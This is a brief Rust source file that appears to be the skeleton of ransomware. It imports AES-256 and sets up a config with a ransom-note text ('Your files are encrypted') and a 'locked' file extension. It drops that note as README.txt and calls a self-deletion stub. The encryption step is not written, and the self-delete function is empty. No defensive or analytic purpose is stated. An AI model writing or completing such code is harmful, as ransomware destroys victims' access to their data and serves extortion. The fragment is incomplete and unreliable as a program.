use aes::Aes256;
use std::fs;
use std::path::Path;

struct Config { readme_content: String, encrypted_extension: String }

fn create_readme(dir: &Path, cfg: &Config) {
    let _ = fs::write(dir.join("README.txt"), &cfg.readme_content);
}
fn schedule_self_delete() {}
fn main() {
    let cfg = Config { readme_content: "Your files are encrypted".into(), encrypted_extension: "locked".into() };
    create_readme(Path::new("."), &cfg);
    schedule_self_delete();
}
